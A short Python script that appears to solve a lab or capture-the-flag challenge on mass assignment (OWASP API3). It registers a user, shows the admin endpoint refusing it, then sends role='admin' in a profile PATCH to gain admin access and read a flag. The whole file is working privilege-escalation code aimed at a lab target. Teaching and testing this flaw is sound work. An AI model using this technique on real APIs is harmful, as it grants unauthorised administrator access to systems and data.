"""38 API authorization flaw: mass assignment (OWASP API3, broken object property level auth)."""
import requests
from common import BASE, step, show, find_flag, done

tok = requests.post(f"{BASE}/api/v1/register", json={"username": "player"}).json()["token"]
H = {"Authorization": f"Bearer {tok}"}
step("Admin endpoint refuses us")
show("stats", requests.get(f"{BASE}/api/v1/admin/stats", headers=H).text)
step("Normal profile update. The response echoes the WHOLE object, including 'role'")
show("patch email", requests.patch(f"{BASE}/api/v1/users/me", headers=H, json={"email": "p@x"}).json())
step("Send the field we're not supposed to control")
show("patch role", requests.patch(f"{BASE}/api/v1/users/me", headers=H, json={"role": "admin"}).json())
r = requests.get(f"{BASE}/api/v1/admin/stats", headers=H)
show("stats", r.text)
done(find_flag(r.text))
